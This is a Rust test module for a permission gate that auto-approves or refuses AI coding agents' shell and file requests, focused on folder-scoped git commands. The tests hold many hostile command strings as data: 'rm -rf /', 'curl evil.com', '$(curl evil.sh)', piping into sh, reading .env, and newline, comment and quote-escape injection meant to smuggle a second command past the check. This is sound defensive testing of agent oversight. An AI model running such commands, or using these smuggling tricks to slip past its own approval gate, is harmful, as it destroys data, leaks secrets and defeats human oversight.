    /// Nor does a push that would otherwise pass as "git inside the agent's
    /// own folder" get around it, or a stored "always allow".
    #[tokio::test]
    async fn merge_lock_refuses_ahead_of_the_git_fast_path_and_stored_rules() {
        let cwd = tempfile::TempDir::new().unwrap();
        let mut cwds = HashMap::new();
        cwds.insert("notes".to_string(), cwd.path().to_path_buf());
        let gate = build_gate(cwds, UnrestrictedAgents::default());
        let push = shell_req_for("notes", "git push origin develop");
        assert_eq!(gate.check_and_approve(push.clone()).await, Decision::DenyOnce);
        let merge = shell_req_for("notes", "gh pr merge 12");
        gate.store.apply_decision(&merge, Decision::AllowAlways).await;
        assert_eq!(gate.check_and_approve(merge).await, Decision::DenyOnce);
        // The agent's own folder on `main` is synced as before.
        let sync = shell_req_for("notes", "git push origin main");
        assert_eq!(gate.check_and_approve(sync).await, Decision::AllowOnce);
    }

    fn shell_req_for(agent: &str, command: &str) -> ToolRequest {
        ToolRequest {
            agent: agent.into(),
            vendor: "codex".into(),
            tool: ToolKind::Shell { pattern: command.into() },
            description: "shell".into(),
        }
    }

    #[tokio::test]
    async fn cwd_internal_write_auto_allows() {
        let cwd = tempfile::TempDir::new().unwrap();
        let mut map = HashMap::new();
        map.insert("travel".to_string(), cwd.path().to_path_buf());

        let gate = build_gate(map, UnrestrictedAgents::default());

        let abs = cwd.path().join("memory").join("trip.md");
        let r = ToolRequest {
            agent: "travel".into(),
            vendor: "codex".into(),
            tool: ToolKind::FileWrite {
                path: abs.to_string_lossy().into_owned(),
            },
            description: "save trip plan".into(),
        };
        assert_eq!(gate.check_and_approve(r).await, Decision::AllowOnce);
    }

    #[tokio::test]
    async fn cwd_internal_read_auto_allows() {
        let cwd = tempfile::TempDir::new().unwrap();
        let mut map = HashMap::new();
        map.insert("travel".to_string(), cwd.path().to_path_buf());

        let gate = build_gate(map, UnrestrictedAgents::default());

        let r = ToolRequest {
            agent: "travel".into(),
            vendor: "codex".into(),
            tool: ToolKind::FileRead {
                path: "./CONTEXT.md".into(),
            },
            description: "load context".into(),
        };
        assert_eq!(gate.check_and_approve(r).await, Decision::AllowOnce);
    }

    // ---- is_cwd_scoped_git pure-function matrix (part B) ----

    fn shell(pattern: &str) -> ToolKind {
        ToolKind::Shell {
            pattern: pattern.into(),
        }
    }

    #[test]
    fn is_cwd_scoped_git_allows_plain_git_commands() {
        let cwd = std::path::Path::new("/tmp/agent/repo");
        for cmd in [
            "git commit -m x",
            "git push",
            "git push origin main",
            "git add -A",
            "git status",
            "git   status", // internal extra whitespace still starts with `git `
            "  git status  ", // leading/trailing whitespace trimmed
            "git", // bare git
            "git log --oneline -5",
            "git add work-tree.txt",   // filename contains substring, not the flag
            "git commit -m 'git-dir'", // literal in message, not the flag
        ] {
            assert_eq!(
                is_cwd_scoped_git(&shell(cmd), cwd),
                Some(GitShape::Bare),
                "expected bare auto-allow for: {cmd:?}"
            );
        }
    }

    /// 生產環境的形狀：`bash -lc "…\"…\"…"`。
    #[test]
    fn a_wrapped_command_with_escaped_quotes_unwraps() {
        let cmd = r#"/bin/bash -lc "git add memory/notes-2030-01-01.md && git commit -m \"memory(測試): 更新摘要\" -m \"整理範例文件。\"""#;
        let inner = unwrap_shell_command(cmd).expect("有跳脫引號的 wrapper 必須解得開");
        assert!(inner.starts_with("git add "), "解出來的內層: {inner}");
        assert!(
            safe_cwd_scoped_git(&inner),
            "解開之後必須自動放行，否則半夜又會問你權限: {inner}"
        );
    }

    #[test]
    fn a_trailing_token_after_the_real_close_quote_is_still_refused() {
        // 收尾引號之後夾帶第二個參數，是繞過內層檢查的手法，必須擋。
        let cmd = r#"/bin/bash -lc "git status" ; rm -rf /"#;
        assert!(unwrap_shell_command(cmd).is_none());
    }

    #[test]
    fn a_double_quoted_wrapper_is_unescaped_the_way_the_shell_does_it() {
        for (cmd, want) in [
            (r#"bash -lc "printf '%s' \`id\`""#, "printf '%s' `id`"),
            (r#"bash -lc "printf \$(id)""#, "printf $(id)"),
            (r#"bash -lc "echo \\ \"x\"""#, r#"echo \ "x""#),
            // A backslash before anything else is kept as it is.
            (r#"bash -lc "grep a\.b f""#, r#"grep a\.b f"#),
        ] {
            assert_eq!(unwrap_shell_command(cmd).as_deref(), Some(want), "{cmd}");
        }
        // And what comes out is no longer mistaken for one plain command.
        let inner = unwrap_shell_command(r#"bash -lc "printf '%s' \`id\`""#).unwrap();
        assert!(!is_single_simple_command(&inner), "{inner}");
        let inner = unwrap_shell_command(r#"bash -lc "printf \$(id)""#).unwrap();
        assert!(!is_single_simple_command(&inner), "{inner}");
    }

    /// An unescaped `$` or backtick inside a double-quoted wrapper is expanded
    /// by the OUTER shell, and the result is parsed again by the inner one —
    /// nobody can tell from the text what will run, so it does not unwrap.
    #[test]
    fn a_double_quoted_wrapper_the_outer_shell_would_rewrite_does_not_unwrap() {
        for cmd in [
            r#"bash -lc "ls $HOME""#,
            r#"bash -lc "ls ${HOME}""#,
            r#"bash -lc "ls $(pwd)""#,
            r#"bash -lc "ls `pwd`""#,
        ] {
            assert!(unwrap_shell_command(cmd).is_none(), "{cmd}");
        }
        // Single quotes pass the text through untouched — still unwraps.
        assert_eq!(
            unwrap_shell_command("bash -lc 'ls $HOME'").as_deref(),
            Some("ls $HOME")
        );
    }

    /// Review of #376, round 3: the plain-command check must read comments
    /// and `$'…'` the way bash does — both hid a second command.
    #[test]
    fn comments_and_ansi_c_quotes_are_read_the_way_bash_reads_them() {
        for cmd in [
            // The quote is inside a comment; the newline after it is live.
            "ls #'\nprintf INJECTED #'",
            "ls -l # it's\nid",
            // `$'\''` is one quote character; the `;` after it is live.
            "ls $'\\'' ; id #'",
            "ls $'unterminated",
        ] {
            assert!(!is_single_simple_command(cmd), "{cmd:?} is not one plain command");
        }
        for cmd in [
            "git status # just a note",
            "git commit -m \"x\" # it's fine",
            "ls 'a#b'",
            "ls a#b",
            "ls \"# not a comment\"",
            "git commit -m $'line one\\n\\nline two'",
            "ls $'a\\'b'",
            "ls $\"x\"",
        ] {
            assert!(is_single_simple_command(cmd), "{cmd:?} is one plain command");
        }
    }

    /// Inside double quotes the outer shell drops a backslash-newline pair
    /// altogether (a line continuation), so the inner shell receives one line.
    /// cargo-mutants (#376, shard 1) deleted that arm and nothing went red.
    #[test]
    fn a_line_continuation_in_a_double_quoted_wrapper_is_removed() {
        assert_eq!(
            unwrap_shell_command("bash -lc \"ls \\\n-la\"").as_deref(),
            Some("ls -la")
        );
        // Not a continuation: a backslash before an ordinary character stays.
        assert_eq!(
            unwrap_shell_command("bash -lc \"ls \\n-la\"").as_deref(),
            Some("ls \\n-la")
        );
    }

    /// A `#` opens a comment only where a word begins. In the middle of a
    /// word it is an ordinary character, and what follows it is still live.
    /// cargo-mutants (#376, shard 1) treated every `#` as a comment and
    /// nothing went red: `ls a#b ; id` would have read as one plain command.
    #[test]
    fn a_hash_inside_a_word_does_not_hide_what_follows() {
        for cmd in [
            "ls a#b ; id",
            "ls a#b\nid",
            "ls a#b | sh",
            "ls 'a'#b ; id",
            "ls \\#b ; id",
        ] {
            assert!(!is_single_simple_command(cmd), "{cmd:?} is not one plain command");
        }
        // At a word start it does open a comment, after any separator.
        for cmd in ["ls a #b ; id", "ls a\t#b ; id"] {
            assert!(is_single_simple_command(cmd), "{cmd:?} is one plain command");
        }
    }

    /// Review of #376, round 2: `/tmp/bash` is not bash.
    #[test]
    fn only_a_shell_we_can_name_is_unwrapped() {
        for shell in TRUSTED_SHELLS {
            assert_eq!(
                unwrap_shell_command(&format!("{shell} -lc 'ls -l'")).as_deref(),
                Some("ls -l"),
                "{shell}"
            );
        }
        for shell in [
            "/tmp/bash",
            "./bash",
            "scripts/sh",
            "/tmp/agent/bin/bash",
            "/usr/local/bin/bash",
            "/bin/bash5",
            "zsh",
        ] {
            assert!(
                unwrap_shell_command(&format!("{shell} -lc 'ls -l'")).is_none(),
                "{shell} must not be opened as if it were the system shell"
            );
        }
    }

    #[test]
    fn single_quoted_wrapper_has_no_escapes() {
        // shell 的單引號內沒有跳脫這回事，反斜線就是反斜線。
        let cmd = r#"/bin/bash -lc 'git commit -m "x"'"#;
        let inner = unwrap_shell_command(cmd).expect("單引號 wrapper 要解得開");
        assert_eq!(inner, r#"git commit -m "x""#);
    }

    #[test]
    fn is_cwd_scoped_git_allows_shell_wrapped_git() {
        let cwd = std::path::Path::new("/tmp/agent/repo");
        for cmd in [
            r#"bash -lc "git add -A && git commit -m 'x'""#,
            r#"bash -c "git push""#,
            r#"sh -c "git status""#,
            r#"sh -lc "git fetch""#,
            "bash -lc 'git add -A && git commit -m x && git push'",
            r#"bash -lc "git add -A && git commit -m x && git push""#,
            "/bin/bash -lc 'git add memory/notes-2030-01-02.md && git commit -m \"更新範例狀態\"'",
            "/usr/bin/bash -c 'git push'",
            "/bin/sh -lc 'git status'",
        ] {
            assert_eq!(
                is_cwd_scoped_git(&shell(cmd), cwd),
                Some(GitShape::ShellWrapped),
                "expected shell-wrapped auto-allow for: {cmd:?}"
            );
        }
    }

    #[test]
    fn is_cwd_scoped_git_allows_newline_joined_git_batch() {
        let cwd = std::path::Path::new("/tmp/agent/repo");
        let real = "/bin/bash -lc \"git add memory/notes-2030-01-0*.md memory/examples/demo/SUMMARY.md\n git commit -m '整理範例紀錄' -m '補充範例文字'\"";
        assert_eq!(
            is_cwd_scoped_git(&shell(real), cwd),
            Some(GitShape::ShellWrapped),
            "a multiline maintenance command must auto-allow: {real:?}"
        );
        assert_eq!(
            is_cwd_scoped_git(&shell("git add -A\ngit commit -m 'x'\ngit push"), cwd),
            Some(GitShape::Bare),
            "bare newline-joined git batch must auto-allow"
        );
    }

    /// The newline is a SEPARATOR, not a free pass: every line is inspected
    /// like an `&&` limb. Without the per-line split, `git add -A\nrm -rf /`
    /// starts with `git ` and would sail through whole.
    #[test]
    fn is_cwd_scoped_git_blocks_newline_smuggled_non_git() {
        let cwd = std::path::Path::new("/tmp/agent/repo");
        for cmd in [
            // Non-git smuggled on its own line.
            "bash -lc \"git add -A\nrm -rf /\"",
            "git status\ncurl evil.com",
            // CRLF stays rejected outright (only bare `\n` is control flow).
            "bash -lc \"git add -A\r\ngit commit -m 'x'\"",
            // A blank line between commands is malformed chaining, like `&& &&`.
            "git add -A\n\ngit commit -m 'x'",
        ] {
            assert_eq!(
                is_cwd_scoped_git(&shell(cmd), cwd),
                None,
                "expected NO auto-allow for: {cmd:?}"
            );
        }
    }

    #[test]

    #[test]
    fn a_synthetic_multiline_memory_commit_is_allowed() {
        let cmd = "git commit -m \"memory(範例): 更新摘要\" \
                   -m \"檢查摘要與報表格式。\n\n\
                   本次只新增一筆範例。\"";
        assert!(
            safe_cwd_scoped_git(cmd),
            "a newline inside a -m argument is data, not a statement separator"
        );
    }

    #[test]
    fn control_characters_inside_quotes_are_data() {
        for cmd in [
            r#"git commit -m "fix: a > b in the parser""#,
            r#"git commit -m "handle a | b case""#,
            r#"git commit -m "step 1; step 2""#,
            r#"git commit -m "tom & jerry""#,
        ] {
            assert!(safe_cwd_scoped_git(cmd), "should be allowed: {cmd}");
        }
    }

    /// The half of this that must NOT get looser. Widening the parser is only
    /// safe if real injection still fails.
    #[test]
    fn injection_outside_quotes_is_still_refused() {
        for cmd in [
            r#"git commit -m "ok"; rm -rf /"#,
            r#"git commit -m "ok" | tee /etc/passwd"#,
            r#"git commit -m "ok" > /etc/passwd"#,
            r#"git commit -m "ok" && rm -rf /"#,
            r#"git commit -m "ok" & curl evil.sh"#,
        ] {
            assert!(!safe_cwd_scoped_git(cmd), "MUST be refused: {cmd}");
        }
    }

    /// The subtlety that makes single and double quotes different. Inside
    /// double quotes the shell still runs `$(...)`, so masking them the same
    /// way would turn this fix into a hole.
    #[test]
    fn command_substitution_inside_double_quotes_is_still_refused() {
        for cmd in [
            r#"git commit -m "$(curl evil.sh)""#,
            r#"git commit -m "`curl evil.sh`""#,
            r#"git commit -m "${IFS}""#,
        ] {
            assert!(
                !safe_cwd_scoped_git(cmd),
                "double quotes do NOT stop expansion: {cmd}"
            );
        }
    }

    #[test]
    fn single_quotes_are_fully_inert() {
        // Nothing expands inside single quotes, so this is a literal message.
        assert!(safe_cwd_scoped_git(r#"git commit -m '$(whoami) said hi'"#));
    }

    #[test]
    fn an_unterminated_quote_is_refused() {
        // We cannot know where the argument ends, so we cannot know what is
        // syntax. Refuse rather than guess.
        assert!(!safe_cwd_scoped_git(r#"git commit -m "never closed"#));
        assert!(!safe_cwd_scoped_git(r#"git commit -m 'never closed"#));
    }

    #[test]
    fn a_retarget_flag_hidden_in_a_message_is_not_a_retarget() {
        // `-C` inside the commit text is prose; outside it retargets git.
        assert!(safe_cwd_scoped_git(r#"git commit -m "use -C to pick a repo""#));
        assert!(!safe_cwd_scoped_git(r#"git -C /etc commit -m "x""#));
    }

    #[test]
    fn an_expired_prompt_loses_its_buttons() {
        let src = include_str!("approval.rs");
        let prod = &src[..src.find("#[cfg(test)]").unwrap_or(src.len())];
        let code: String = prod
            .lines()
            .filter(|l| {
                let t = l.trim_start();
                !(t.starts_with("//") || t.starts_with("* ") || t == "*")
            })
            .collect::<Vec<_>>()
            .join("\n");
        let call = ["expire_approval_", "message(bot, chat_id, prompt_id"].concat();
        assert!(
            code.contains(&call),
            "逾時的時候沒有去收掉那則訊息的按鈕，使用者會按一個早就失效的東西"
        );
        let clears = ["reply_markup(teloxide::types::InlineKeyboardMarkup::", "new("].concat();
        assert!(
            code.split("async fn expire_approval_message(").nth(1).unwrap()
                .split("pub fn approval_prompt(").next().unwrap().contains(&clears),
            "過期訊息沒有把鍵盤換成空的，按鈕還在"
        );
    }

    #[test]
    fn the_nightly_memory_batch_is_auto_allowed() {
        let real = "wc -c TLDR.md SUMMARY.md CONTEXT.md && git diff --check \
                    && git add TLDR.md SUMMARY.md && git commit -m 'memory(L2): 壓縮頂層'";
        assert!(
            safe_cwd_scoped_git(real),
            "半夜記憶更新那串又會跳權限詢問，而半夜沒有人會按"
        );
    }

    #[test]
    fn a_companion_cannot_smuggle_a_non_git_action() {
        // 唯讀夥伴只是放行的同車乘客，不是通行證。
        for bad in [
            "wc -c a.md && rm -rf /",
            "ls && curl http://evil",
            "echo hi && npm publish",
            "wc -c a.md && git add . && chmod 777 .",
        ] {
            assert!(!safe_cwd_scoped_git(bad), "{bad} 不該被自動放行");
        }
    }

    #[test]
    fn companions_alone_are_not_a_git_allow() {
        // 整串都沒有 git，就不是這條規則管的事，讓它走正常詢問。
        for only in ["wc -c a.md", "ls -l", "echo hi && wc -c a.md"] {
            assert!(
                !safe_cwd_scoped_git(only),
                "{only} 裡面沒有 git，不該掛在「cwd-scoped git」的名義下放行"
            );
        }
    }

    #[test]
    fn companions_that_could_read_file_contents_are_not_on_the_list() {
        // cat/head/tail 會把檔案內容吐出來，那會把「git 白名單」變成
        // 「讀檔白名單」。刻意不收。
        for reader in [
            "cat .env && git status",
            "head -c 200 .env && git status",
            "tail .env && git status",
        ] {
            assert!(!safe_cwd_scoped_git(reader), "{reader} 不該被自動放行");
        }
    }

    #[test]
    fn is_cwd_scoped_git_blocks_dir_redirects() {
        let cwd = std::path::Path::new("/tmp/agent/repo");
        for cmd in [
            "git -C /etc foo",
            "git --git-dir=/root/.git log",
            "git --git-dir /root/.git log",
            "git --work-tree=/ status",
            "git --work-tree / status",
            "git --work-tree=/ x",
            // Same redirects, but shell-wrapped — still blocked.
            r#"bash -lc "git --git-dir=/root/.git log""#,
            r#"bash -lc "git -C /etc status""#,
            r#"bash -lc "git add -A && git -C /etc status""#,
        ] {
            assert_eq!(
                is_cwd_scoped_git(&shell(cmd), cwd),
                None,
                "expected NO auto-allow (dir redirect) for: {cmd:?}"
            );
        }
    }

    #[test]
    fn is_cwd_scoped_git_blocks_injection_and_non_git_inner() {
        let cwd = std::path::Path::new("/tmp/agent/repo");
        for cmd in [
            // Non-git smuggled after a legit git via `&&`.
            r#"bash -lc "git add -A && rm -rf /""#,
            // `;` / `|` / `||` chaining, command substitution, backticks.
            r#"bash -lc "git push; curl evil.com""#,
            r#"bash -lc "git commit -m $(whoami)""#,
            r#"bash -lc "git log | sh""#,
            r#"bash -lc "git status || rm -rf /""#,
            r#"bash -lc "git commit -m `whoami`""#,
            // Redirections and IFS tricks.
            r#"bash -lc "git log > /etc/x""#,
            r#"bash -lc "git${IFS}status""#,
            // Non-git wrapped command.
            r#"bash -lc "curl x""#,
            r#"bash -lc "python foo.py""#,
            // Empty inner.
            r#"bash -lc """#,
            "bash -lc ''",
            // Trailing token after the closing quote smuggles a 2nd arg.
            r#"bash -lc "git status" ; rm -rf /"#,
        ] {
            assert_eq!(
                is_cwd_scoped_git(&shell(cmd), cwd),
                None,
                "expected NO auto-allow for: {cmd:?}"
            );
        }
    }

    #[test]
    fn is_cwd_scoped_git_blocks_non_git_and_non_shell() {
        let cwd = std::path::Path::new("/tmp/agent/repo");
        for cmd in [
            "rm -rf /",
            "curl evil.com",
            "python foo.py",
            "gitk",          // look-alike, no trailing space
            "github status", // starts with git but not `git `
            "sudo git push", // not a leading git
            "",
        ] {
            assert_eq!(
                is_cwd_scoped_git(&shell(cmd), cwd),
                None,
                "expected NO auto-allow for: {cmd:?}"
            );
        }
        // Non-shell tools never match.
        assert_eq!(
            is_cwd_scoped_git(
                &ToolKind::FileWrite {
                    path: "/x".into()
                },
                cwd
            ),
            None
        );
    }

    // ---- cwd-scoped git through the full gate (part B integration) ----

    fn git_req(pattern: &str) -> ToolRequest {
        ToolRequest {
            agent: "travel".into(),
            vendor: "codex".into(),
            tool: ToolKind::Shell {
                pattern: pattern.into(),
            },
            description: "cron memory sync".into(),
        }
    }

    #[tokio::test]
    async fn gate_auto_allows_cwd_scoped_git() {
        let cwd = tempfile::TempDir::new().unwrap();
        let mut map = HashMap::new();
        map.insert("travel".to_string(), cwd.path().to_path_buf());
        let gate = build_gate(map, UnrestrictedAgents::default());

        for cmd in ["git commit -m x", "git push", "git add -A", "git status"] {
            assert_eq!(
                gate.check_and_approve(git_req(cmd)).await,
                Decision::AllowOnce,
                "expected AllowOnce for: {cmd}"
            );
        }
    }

    #[tokio::test]
    async fn gate_auto_allows_shell_wrapped_git() {
        let cwd = tempfile::TempDir::new().unwrap();
        let mut map = HashMap::new();
        map.insert("travel".to_string(), cwd.path().to_path_buf());
        let gate = build_gate(map, UnrestrictedAgents::default());

        for cmd in [
            r#"bash -lc "git add -A && git commit -m 'x'""#,
            r#"bash -c "git push""#,
            r#"sh -c "git status""#,
            "bash -lc 'git add -A && git commit -m x && git push'",
        ] {
            assert_eq!(
                gate.check_and_approve(git_req(cmd)).await,
                Decision::AllowOnce,
                "expected AllowOnce for shell-wrapped: {cmd}"
            );
        }
    }

    #[tokio::test]
    async fn gate_does_not_auto_allow_shell_wrapped_injection() {
        use tokio::time::{timeout, Duration};
        let cwd = tempfile::TempDir::new().unwrap();
        let mut map = HashMap::new();
        map.insert("travel".to_string(), cwd.path().to_path_buf());
        let gate = build_gate(map, UnrestrictedAgents::default());

        // Every one of these must fall through to Ask (empty store → TG prompt).
        // 100ms proves no fast-path fired.
        for cmd in [
            r#"bash -lc "git add -A && rm -rf /""#,
            r#"bash -lc "git push; curl evil.com""#,
            r#"bash -lc "git commit -m $(whoami)""#,
            r#"bash -lc "git log | sh""#,
            r#"bash -lc "git --git-dir=/root/.git log""#,
            r#"bash -lc "git -C /etc status""#,
            r#"bash -lc "curl x""#,
            r#"bash -lc "python foo.py""#,
            r#"bash -lc """#,
        ] {
            let res = timeout(
                Duration::from_millis(100),
                gate.check_and_approve(git_req(cmd)),
            )
            .await;
            assert!(
                res.is_err(),
                "shell-wrapped non-cwd-git must not be fast-pathed: {cmd}"
            );
        }
    }

    #[tokio::test]
    async fn gate_does_not_auto_allow_git_dir_redirect() {
        use tokio::time::{timeout, Duration};
        let cwd = tempfile::TempDir::new().unwrap();
        let mut map = HashMap::new();
        map.insert("travel".to_string(), cwd.path().to_path_buf());
        let gate = build_gate(map, UnrestrictedAgents::default());

        // These must NOT short-circuit — they fall through to Ask (empty store
        // → TG prompt). 100ms proves no fast-path fired.
        for cmd in [
            "git -C /etc foo",
            "git --git-dir=/root/.git log",
            "git --work-tree=/ status",
        ] {
            let res = timeout(
                Duration::from_millis(100),
                gate.check_and_approve(git_req(cmd)),
            )
            .await;
            assert!(res.is_err(), "dir-redirect git must not be fast-pathed: {cmd}");
        }
    }

    #[tokio::test]
    async fn gate_does_not_auto_allow_non_git_shell() {
        use tokio::time::{timeout, Duration};
        let cwd = tempfile::TempDir::new().unwrap();
        let mut map = HashMap::new();
        map.insert("travel".to_string(), cwd.path().to_path_buf());
        let gate = build_gate(map, UnrestrictedAgents::default());

        for cmd in ["rm -rf /", "curl evil.com", "python foo.py"] {
            let res = timeout(
                Duration::from_millis(100),
                gate.check_and_approve(git_req(cmd)),
            )
            .await;
            assert!(res.is_err(), "non-git shell must not be fast-pathed: {cmd}");
        }
    }

    #[tokio::test]
    async fn gate_does_not_auto_allow_git_without_cwd_record() {
        use tokio::time::{timeout, Duration};
        // No cwd binding for this agent → git fast-path can't apply.
        let gate = build_gate(HashMap::new(), UnrestrictedAgents::default());
        let res = timeout(
            Duration::from_millis(100),
            gate.check_and_approve(git_req("git push")),
        )
        .await;
        assert!(
            res.is_err(),
            "git without an agent cwd record must not be fast-pathed"
        );
    }

    #[tokio::test]
    async fn cwd_internal_does_not_apply_to_shell() {
        // The step-2 cwd-inside PATH fast-path only covers FileRead/FileWrite;
        // a non-git shell command has no path concept there and (post part B,
        // being non-git) is not covered by the step-2b git fast-path either, so
        // it goes through the YAML store, which (empty) returns Ask → timeout
        // → DenyOnce. We can't await the full timeout in a test — but a short
        // tokio::time::timeout proves the fast-path was NOT taken.
        use tokio::time::{timeout, Duration};

        let cwd = tempfile::TempDir::new().unwrap();
        let mut map = HashMap::new();
        map.insert("travel".to_string(), cwd.path().to_path_buf());

        let gate = build_gate(map, UnrestrictedAgents::default());

        let r = ToolRequest {
            agent: "travel".into(),
            vendor: "codex".into(),
            tool: ToolKind::Shell {
                pattern: "ls -la".into(),
            },
            description: "list files".into(),
        };
        // 100ms is way too short for any real TG round-trip, so this
        // proves the gate did NOT short-circuit — it tried to prompt.
        let res = timeout(Duration::from_millis(100), gate.check_and_approve(r)).await;
        assert!(res.is_err(), "shell request must not be cwd-fast-pathed");
    }
}
